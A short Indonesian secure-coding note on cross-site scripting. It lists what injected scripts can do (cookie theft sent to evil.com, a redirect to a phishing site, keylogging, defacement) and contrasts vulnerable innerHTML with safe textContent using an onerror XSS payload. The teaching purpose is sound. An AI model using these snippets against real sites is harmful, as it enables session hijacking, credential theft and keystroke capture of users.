## cATATAN
// Script jahat bisa:

// 1. Mencuri cookie (session hijacking)
new Image().src = "https://evil.com/steal?cookie=" + document.cookie;

// 2. Redirect ke phishing
window.location = "https://fake-bank.com";

// 3. Keylogging
document.onkeypress = (e) => {
    new Image().src = "https://evil.com/log?key=" + e.key;
};

// 4. Memodifikasi halaman
document.body.innerHTML = "<h1>Situs diretas!</h1>";

// VULNERABLE - innerHTML mengeksekusi HTML/script
element.innerHTML = userInput;
// Input: <img src=x onerror="alert('XSS')">
// Result: Script dieksekusi!

// SECURE - textContent menampilkan sebagai teks biasa
element.textContent = userInput;
// Input: <img src=x onerror="alert('XSS')">
// Result: Teks "<img src=x onerror="alert('XSS')">" ditampilkan